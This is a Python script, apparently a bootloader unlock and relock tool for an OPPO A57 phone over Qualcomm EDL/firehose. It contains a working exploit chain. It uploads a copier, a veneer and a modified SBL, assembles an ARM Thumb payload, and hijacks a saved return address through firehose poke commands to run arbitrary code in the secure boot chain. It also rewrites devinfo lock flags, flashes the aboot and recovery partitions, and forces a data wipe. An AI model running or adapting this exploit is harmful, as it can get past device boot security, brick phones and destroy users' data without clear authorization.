"""A57 解锁/回锁 runner —— ACE (saved LR 劫持) 触发 copier/SBL。

  LR 槽 0x0805CF04 <- WX payload -> veneer 0x08080000 -> copier 0x0807F000
  -> 搬 SBL 段 -> SBL 入口 -> hook aboot -> 解锁/回锁
"""
import hashlib, json, subprocess, sys, time
from datetime import datetime
from pathlib import Path


def _check_deps():
    missing = []
    try:
        import keystone  # noqa: F401
    except ImportError:
        missing.append('keystone-engine')
    try:
        import serial  # noqa: F401
    except ImportError:
        missing.append('pyserial')
    if missing:
        print('=' * 56)
        print('[错误] 缺少 Python 依赖:')
        for m in missing:
            print(f'   - {m}')
        print('')
        print('安装命令:')
        print('   pip install ' + ' '.join(missing))
        print('=' * 56)
        sys.exit(1)
    if not (Path(__file__).resolve().parent / 'a57_firehose.py').exists():
        print('[错误] 缺少 a57_firehose.py (需与本脚本同目录)')
        sys.exit(1)


_check_deps()

from keystone import Ks, KS_ARCH_ARM, KS_MODE_THUMB  # noqa: E402
from a57_firehose import find_9008, Firehose  # noqa: E402

ROOT = Path(__file__).resolve().parent.parent  # 脚本在 scripts/ 下, 根目录是上一级
IMAGES = ROOT / 'images'
EDL = ROOT / 'tools' / 'edl.exe'
FIREHOSE = ROOT / 'tools' / 'prog_emmc_firehose_8937_ddr.mbn'
LOGS = ROOT / 'logs'
TEMP = ROOT / 'temp'

SBL = IMAGES / 'sbl1_v32_v47_force_scm.mbn'
COPIER = IMAGES / 'a57_copier_v5.bin'
WRAPPER = IMAGES / 'aboot_wrapper_v47.bin'

# 回锁镜像: wrapper 内 setter(0,0) -> SCM 0x203 -> TZ 写 locked
RELOCK_SBL = IMAGES / 'sbl1_v32_v48_relock.mbn'
RELOCK_WRAPPER = IMAGES / 'aboot_wrapper_v48.bin'

STAGE = 0x82000000
COPIER_LOC = 0x0807F000
VENEER_LOC = 0x08080000
WX = 0x080B0000
LR_SLOT = 0x0805CF04
LR_ORIG = 0x08038D5D
WRAP_OFF = 0x400
BOOTINFO_DEFAULT = 0x08003100
BOOTINFO_VAL = 0x10000
BOOTINFO_LIT_OFF = 0x0EC

VENEER = bytes.fromhex('4ff20000c0f607000047')


def sha(p):
    return hashlib.sha256(Path(p).read_bytes()).hexdigest()


def log(msg):
    line = f'[{datetime.now():%H:%M:%S}] {msg}'
    print(line, flush=True)
    try:
        LOGS.mkdir(exist_ok=True)
        with (LOGS / 'unlock_diag.log').open('a', encoding='utf-8') as f:
            f.write(line + '\n')
    except Exception:
        pass


def load_firehose():
    log('Sahara 上传 firehose (edl --loader <loader> upload-loader)...')
    # --loader 必须在子命令前; upload-loader 只传 loader, 不读 GPT/分区
    cmd = [str(EDL), '--loader', str(FIREHOSE), '--memory', 'Sdcc',
           '--vid', '05c6', '--pid', '9008', 'upload-loader']
    r = subprocess.run(cmd, capture_output=True, text=True, timeout=180,
                       encoding='utf-8', errors='replace')
    out = (r.stdout or '') + (r.stderr or '')
    log(f'  edl exit={r.returncode}: {out.strip()[-200:]}')
    if 'already in firehose' in out.lower() or 'firehose' in out.lower() and r.returncode == 0:
        log('  loader 已上传 / 已在 firehose')
    time.sleep(1.5)


def _edl(*args, timeout=180):
    cmd = [str(EDL), '--loader', str(FIREHOSE), '--memory', 'Sdcc',
           '--vid', '05c6', '--pid', '9008'] + list(args)
    r = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout,
                       encoding='utf-8', errors='replace')
    return r.returncode, (r.stdout or '') + (r.stderr or '')


ABOOT_REF = IMAGES / 'aboot_A32_ref.mbn'


def check_aboot():
    """校验设备 aboot 是否为 A.32; 不是则备份后自动刷入 A.32。"""
    if not ABOOT_REF.exists():
        log('  跳过 aboot 校验: 缺少参考镜像 aboot_A32_ref.mbn')
        return True
    log('校验当前 aboot 分区...')
    TEMP.mkdir(exist_ok=True)
    tmp = TEMP / '_aboot_read.img'
    rc, out = _edl('read-part', 'aboot', str(tmp))
    if rc != 0 or not tmp.exists():
        log(f'  读取 aboot 失败, 中止: {out.strip()[-140:]}')
        return False
    cur = tmp.read_bytes()
    ref = ABOOT_REF.read_bytes()
    n = min(len(cur), len(ref))
    match = cur[:n] == ref[:n]
    log(f'  参考: {len(ref)}B sha={sha(ABOOT_REF)[:16]}')
    log(f'  设备: {len(cur)}B sha={hashlib.sha256(cur).hexdigest()[:16]}')
    if match:
        log(f'  ✓ aboot = A.32 (前 {n}B 逐字节匹配), hook 地址有效')
        return True

    diff = next((i for i in range(n) if cur[i] != ref[i]), n)
    log(f'  ✗ 非 A.32 aboot! 首个差异 @0x{diff:X}')
    # 备份当前 aboot
    bak = TEMP / '_aboot_before_flash.img'
    bak.write_bytes(cur)
    log(f'  已备份当前 aboot -> {bak.name} sha={hashlib.sha256(cur).hexdigest()[:16]}')
    # 刷入 A.32
    log('  正在刷入 A.32 aboot (官方签名, 升级方向 ARB 通常允许)...')
    rc, out = _edl('write-part', 'aboot', str(ABOOT_REF))
    if rc != 0:
        log(f'  ✗ 刷入失败: {out.strip()[-200:]}')
        return False
    log('  刷入完成, 读回验证...')
    rc, out = _edl('read-part', 'aboot', str(tmp))
    if rc != 0 or not tmp.exists():
        log(f'  ✗ 读回失败: {out.strip()[-140:]}')
        return False
    v = tmp.read_bytes()
    good = v[:n] == ref[:n]
    log(f'  读回: sha={hashlib.sha256(v).hexdigest()[:16]} -> '
        f'{"✓ A.32 已生效" if good else "✗ 不一致, 中止"}')
    return good


RECOVERY_REF = IMAGES / 'recovery_A32.img'


def check_recovery():
    """校验设备 recovery 是否为 A.32; 不是则备份后自动刷入 A.32。"""
    if not RECOVERY_REF.exists():
        log('  跳过 recovery 校验: 缺少参考镜像 recovery_A32.img')
        return True
    log('校验当前 recovery 分区...')
    TEMP.mkdir(exist_ok=True)
    tmp = TEMP / '_recovery_read.img'
    rc, out = _edl('read-part', 'recovery', str(tmp))
    if rc != 0 or not tmp.exists():
        log(f'  读取 recovery 失败, 中止: {out.strip()[-140:]}')
        return False
    cur = tmp.read_bytes()
    ref = RECOVERY_REF.read_bytes()
    n = min(len(cur), len(ref))
    match = cur[:n] == ref[:n]
    log(f'  参考: {len(ref)}B sha={hashlib.sha256(ref).hexdigest()[:16]}')
    log(f'  设备: {len(cur)}B sha={hashlib.sha256(cur).hexdigest()[:16]}')
    if match:
        log(f'  ✓ recovery = A.32 (前 {n}B 逐字节匹配)')
        return True

    diff = next((i for i in range(n) if cur[i] != ref[i]), n)
    log(f'  ✗ 非 A.32 recovery! 首个差异 @0x{diff:X}')
    bak = TEMP / '_recovery_before_flash.img'
    bak.write_bytes(cur)
    log(f'  已备份当前 recovery -> {bak.name} sha={hashlib.sha256(cur).hexdigest()[:16]}')
    log('  正在刷入 A.32 recovery...')
    rc, out = _edl('write-part', 'recovery', str(RECOVERY_REF))
    if rc != 0:
        log(f'  ✗ 刷入失败: {out.strip()[-200:]}')
        return False
    log('  刷入完成, 读回验证...')
    rc, out = _edl('read-part', 'recovery', str(tmp))
    if rc != 0 or not tmp.exists():
        log(f'  ✗ 读回失败: {out.strip()[-140:]}')
        return False
    v = tmp.read_bytes()
    good = v[:n] == ref[:n]
    log(f'  读回: sha={hashlib.sha256(v).hexdigest()[:16]} -> '
        f'{"✓ A.32 recovery 已生效" if good else "✗ 不一致, 中止"}')
    return good


DEVINFO_MAGIC = b'ANDROID-BOOT!'


def fix_devinfo(relock=False):
    """确保 devinfo magic 有效, 并设置解锁/回锁标志。

    relock=False: [+0x10]=1  -> is_unlocked()=0 -> "unlocked"
    relock=True : [+0x10]=0  -> is_unlocked()=1 -> "locked"

    aboot 0x8F62C1F4 会 memcmp(devinfo, magic, 13); 不匹配则走 0x8F62C230
    重置分支, 把 +0x10/+0x14 清 0 并写回分区, 每次开机都会抹掉解锁状态。
    """
    want = 0 if relock else 1
    tag = '回锁' if relock else '解锁'
    log(f'检查 devinfo (magic + {tag}标志)...')
    TEMP.mkdir(exist_ok=True)
    tmp = TEMP / '_devinfo_read.img'
    rc, out = _edl('read-part', 'devinfo', str(tmp))
    if rc != 0 or not tmp.exists():
        log(f'  读取 devinfo 失败, 跳过: {out.strip()[-140:]}')
        return False
    d = bytearray(tmp.read_bytes())
    ok_magic = d[0:13] == DEVINFO_MAGIC
    cur = d[0x10]
    log(f'  当前: magic={"OK" if ok_magic else "INVALID"} '
        f'+0x10={cur:02X} ({"unlocked" if cur == 1 else "locked"})')
    if ok_magic and cur == want:
        log(f'  devinfo 已有效且 {tag}, 跳过写入')
        return True

    d[0:13] = DEVINFO_MAGIC
    d[0x10:0x14] = want.to_bytes(4, 'little')
    d[0x14:0x18] = (0).to_bytes(4, 'little')   # critical 未解锁
    d[0x18:0x1C] = (1).to_bytes(4, 'little')
    d[0xE0:0xE4] = (1).to_bytes(4, 'little')
    fixed = TEMP / '_devinfo_fixed.img'
    fixed.write_bytes(d)
    log(f'  构造并写入({tag}): sha={hashlib.sha256(bytes(d)).hexdigest()[:16]} '
        f'+0x10={want}')
    rc, out = _edl('write-part', 'devinfo', str(fixed))
    if rc != 0:
        log(f'  写入失败: {out.strip()[-140:]}')
        return False
    rc, out = _edl('read-part', 'devinfo', str(tmp))
    if rc != 0:
        log('  读回验证失败')
        return False
    v = tmp.read_bytes()
    good = v[0:13] == DEVINFO_MAGIC and v[0x10] == want
    log(f'  读回: magic={"OK" if v[0:13] == DEVINFO_MAGIC else "BAD"} '
        f'+0x10={v[0x10]:02X} -> {"成功" if good else "失败"}')
    return good


def write_wipe_bcb():
    """写 misc BCB: 下次开机进 recovery 真正格式化 data 分区。"""
    log('写 misc BCB (boot-recovery + --format_data, OPPO 官方 recovery 真格式化)...')
    rc, out = _edl('write-part', 'misc', str(IMAGES / 'misc_formatdata_oppo.img'))
    if rc != 0:
        log(f'  写入 misc 失败: {out.strip()[-200:]}')
        return False
    log('  misc BCB 已写入')
    return True


def wipe_data():
    """写 misc BCB 并重启, 触发自动 wipe。"""
    log('=== 自动清除数据 (wipe data/cache) ===')
    if not write_wipe_bcb():
        return False
    rc, out = _edl('reset')
    log(f'  重启命令: exit={rc}')
    return True


def upload_bytes(fh, addr, data, chunk=8):
    data = bytes(data)
    padded = data + bytes((-len(data)) % chunk)
    for off in range(0, len(padded), chunk):
        val = int.from_bytes(padded[off:off+chunk], 'little')
        fh.request(f'<poke address64="0x{addr+off:x}" SizeInBytes="{chunk}" value="0x{val:x}" />')


def main():
    argv = sys.argv[1:]
    relock = '--relock' in argv or '--lock' in argv
    devinfo_only = '--devinfo-only' in argv
    wipe = '--wipe' in argv

    if wipe:
        find_9008()
        load_firehose()
        return 0 if wipe_data() else 1

    if devinfo_only:
        log('=== 仅修 devinfo 模式 (不做 ACE) ===')
        port = find_9008().device
        log(f'设备 {port}')
        load_firehose()
        if not check_aboot():
            return 1
        if not check_recovery():
            return 1
        ok = fix_devinfo(relock=relock)
        log(f'结果: {"成功" if ok else "失败"}')
        return 0 if ok else 1

    if relock:
        sbl_path, wrap_path, action = RELOCK_SBL, RELOCK_WRAPPER, '回锁'
    else:
        sbl_path, wrap_path, action = SBL, WRAPPER, '解锁'

    result = {'started': datetime.now().isoformat(),
              'method': f'ACE(saved LR hijack) - {action}'}
    log(f'=== {action}前自检 ===')
    sbl = sbl_path.read_bytes(); cop = COPIER.read_bytes(); wrap = wrap_path.read_bytes()
    assert len(sbl) == 368964, f'SBL 长度异常 {len(sbl)}'
    assert sbl[WRAP_OFF:WRAP_OFF+len(wrap)] == wrap, 'wrapper 未嵌入'
    log(f'自检通过: SBL={sbl_path.name} sha={sha(sbl_path)[:16]}, '
        f'wrapper@0x{WRAP_OFF:X} 匹配')

    port = find_9008().device
    log(f'设备 {port}')

    # 关键: 绝不能先向 Sahara 端口发 XML/firehose nop —— 会推进 Error 状态,
    # 导致 edl hello 报 "unexpected packet"。edl --loader 自己判断模式, 幂等安全。
    load_firehose()

    if not check_aboot():
        return 1
    if not check_recovery():
        return 1
    fix_devinfo(relock=relock)
    # 写 wipe BCB: 让本次 ACE 触发的重启进入 recovery 自动清 data/cache。
    # 解锁: 清 data 后解锁警告屏才会正确显示;
    # 回锁: data 按解锁态密钥加密, locked 下无法解密, 必须先清。
    if not write_wipe_bcb():
        return 1
    time.sleep(1)

    with Firehose(port) as fh:
        fh.nop()
        log('firehose 存活')

        # 前置校验, 任一不过即中止
        lr = fh.peek32(LR_SLOT)
        bi = fh.peek32(BOOTINFO_DEFAULT)
        log(f'前置: LR槽=0x{lr:08X} (期望0x{LR_ORIG:08X}), bootinfo=0x{bi:08X} (期望0x{BOOTINFO_VAL:X})')
        if lr != LR_ORIG:
            raise RuntimeError(f'LR 槽不匹配: 0x{lr:08X}')
        if bi != BOOTINFO_VAL:
            raise RuntimeError(f'bootinfo 不匹配: 0x{bi:08X}')

        # 1) 上传 copier
        log(f'上传 copier ({len(cop)}B) -> 0x{COPIER_LOC:08X}')
        upload_bytes(fh, COPIER_LOC, cop)
        blit = fh.peek32(COPIER_LOC + BOOTINFO_LIT_OFF)
        log(f'  copier bootinfo 字面量 @0x{COPIER_LOC+BOOTINFO_LIT_OFF:08X} = 0x{blit:08X}')
        if blit != BOOTINFO_DEFAULT:
            fh.request(f'<poke address64="0x{COPIER_LOC+BOOTINFO_LIT_OFF:x}" SizeInBytes="4" value="0x{BOOTINFO_DEFAULT:x}" />')
            log(f'  patch 字面量 -> 0x{BOOTINFO_DEFAULT:08X}')

        # 2) 上传 veneer
        log(f'上传 veneer ({len(VENEER)}B) -> 0x{VENEER_LOC:08X}')
        upload_bytes(fh, VENEER_LOC, VENEER, chunk=4)

        # 3) 上传 SBL
        log(f'上传 SBL ({len(sbl)}B) -> 0x{STAGE:08X} (约需数分钟)')
        t0 = time.monotonic(); last = 0
        padded = sbl + bytes((-len(sbl)) % 8)
        for off in range(0, len(padded), 8):
            val = int.from_bytes(padded[off:off+8], 'little')
            fh.request(f'<poke address64="0x{STAGE+off:x}" SizeInBytes="8" value="0x{val:x}" />')
            if off - last >= 0x20000:
                log(f'  {off}/{len(padded)} ({time.monotonic()-t0:.0f}s)'); last = off
        log(f'  SBL 上传完成 ({time.monotonic()-t0:.0f}s)')

        # 4) 回读校验
        checks = {
            'sbl_head': fh.peek(STAGE, 8) == bytes(sbl[:8]),
            'wrapper': fh.peek(STAGE+WRAP_OFF, len(wrap)) == wrap,
            'copier_head': fh.peek(COPIER_LOC, 8) == bytes(cop[:8]),
            'veneer': fh.peek(VENEER_LOC, len(VENEER)) == VENEER,
        }
        log(f'回读校验: {checks}')
        if not all(checks.values()):
            raise RuntimeError(f'上传校验失败: {checks}')

        # 5) ACE payload: 写哨兵 + 跳 veneer + 跳回原 LR
        SENTINEL = 0x080B0100
        SENTINEL_VAL = 0xA57F5EED
        fh.request(f'<poke address64="0x{SENTINEL:x}" SizeInBytes="4" value="0x0" />')
        ks = Ks(KS_ARCH_ARM, KS_MODE_THUMB)
        asm = (f'movw r0,#0x{SENTINEL_VAL & 0xffff:x}; '
               f'movt r0,#0x{SENTINEL_VAL >> 16:x}; '
               f'movw r1,#0x{SENTINEL & 0xffff:x}; '
               f'movt r1,#0x{SENTINEL >> 16:x}; '
               f'str r0,[r1]; '
               f'b.w 0x{VENEER_LOC:08x}; '
               f'b.w 0x{LR_ORIG-1:08x}')
        ace = bytes(ks.asm(asm, WX)[0])
        log(f'ACE payload @0x{WX:08X}: {ace.hex()}')
        upload_bytes(fh, WX, ace, chunk=4)
        assert fh.peek(WX, len(ace)) == ace, 'ACE payload 回读失败'

        # 6) 触发: 覆盖 LR 槽, 再发 peek 推进 parse_command 返回
        log(f'*** 触发: LR槽 0x{LR_SLOT:08X} <- 0x{WX|1:08X} (ACE) ***')
        result['launched'] = True
        trigger = f'<poke address64="0x{LR_SLOT:x}" SizeInBytes="4" value="0x{WX|1:x}" />'
        try:
            resp = fh.request(trigger, timeout=3.0)
            log(f'触发包 ACK={b"ACK" in resp}')
        except Exception as e:
            log(f'触发写出/ACK异常(按已触发处理): {e}')
        # 哨兵可能被 copier 冲掉, 仅作辅助证据
        try:
            sent = fh.peek(SENTINEL, 4)
            sentinel = sent.hex() if sent else None
            log(f'推进 peek 哨兵 0x{SENTINEL:08X} = {sentinel}')
            result['sentinel_readback'] = sentinel
        except Exception as e:
            log(f'推进 peek 异常(设备可能已跳走): {type(e).__name__}: {e}')
            result['sentinel_readback'] = f'err:{e}'

    # 7) 观察设备是否离开 9008
    log('观察设备重启 (最多 20s)...')
    saw_9008 = True
    for i in range(1, 5):
        time.sleep(5)
        try:
            r = subprocess.run(['powershell', '-NoProfile', '-Command',
                "(Get-PnpDevice -Class Ports -EA SilentlyContinue|Where-Object {$_.Status -eq 'OK' -and $_.FriendlyName -match 'Qualcomm'}|Select-Object -ExpandProperty FriendlyName)-join ','"],
                capture_output=True, text=True, timeout=10)
            q = (r.stdout or '').strip()
        except Exception as e:
            q = f'err:{e}'
        log(f'  {i*5}s: {q or "(无 Qualcomm 端口)"}')
        if 'QDLoader' in q or '9008' in q:
            saw_9008 = True
        if saw_9008 and not q.startswith('err:') and 'QDLoader' not in q and '9008' not in q:
            log('*** 设备已离开 9008 (可能已进入 SBL/fastboot) ***')
            result['left_edl'] = True
            break
    else:
        result['left_edl'] = False

    LOGS.mkdir(exist_ok=True)
    out = LOGS / 'unlock_ace_result.json'
    out.write_text(json.dumps(result, indent=2, ensure_ascii=False), encoding='utf-8')
    log(f'结果写入 {out}')
    return 0


if __name__ == '__main__':
    try:
        sys.exit(main())
    except Exception as e:
        log(f'ERROR: {e}')
        sys.exit(1)
